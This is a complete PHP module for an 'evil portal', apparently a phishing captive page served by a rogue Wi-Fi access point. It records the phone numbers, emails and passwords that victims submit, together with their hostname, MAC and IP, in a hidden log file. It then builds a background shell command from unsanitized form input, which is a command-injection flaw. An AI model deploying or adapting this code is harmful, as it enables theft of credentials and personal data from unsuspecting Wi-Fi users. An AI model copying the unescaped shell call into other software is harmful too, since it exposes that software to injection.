<?php namespace evilportal;

class MyPortal extends Portal
{
    private function logLine($line)
    {
        $reflector = new \ReflectionClass(get_class($this));
        $logPath = dirname($reflector->getFileName());
        file_put_contents("{$logPath}/.logs", "[" . date('Y-m-d H:i:s') . "] {$line}\n", FILE_APPEND);
    }

    public function handleAuthorization()
    {
        if (isset($_POST['phone'])) {
            $phone = $_POST['phone'];
            $this->logLine("phone: {$phone}");
        }
        if (isset($_POST['email'])) {
            $email = $_POST['email'];
            $this->logLine("email: {$email}");
        }
        if (isset($_POST['password'])) {
            $pwd = $_POST['password'];
            $this->logLine("password: {$pwd}");
        }

        $hostname = isset($_POST['hostname']) ? $_POST['hostname'] : 'hostname';
        $mac = isset($_POST['mac']) ? $_POST['mac'] : 'mac';
        $ip = isset($_POST['ip']) ? $_POST['ip'] : 'ip';
        $this->logLine("hostname: {$hostname} mac: {$mac} ip: {$ip}");

        $notifyVal = isset($_POST['phone']) ? $_POST['phone'] : (isset($_POST['email']) ? $_POST['email'] : 'user');
        $this->execBackground("notify {$notifyVal}");

        parent::handleAuthorization();
    }

    public function onSuccess() { parent::onSuccess(); }
    public function showError() { parent::showError(); }
}
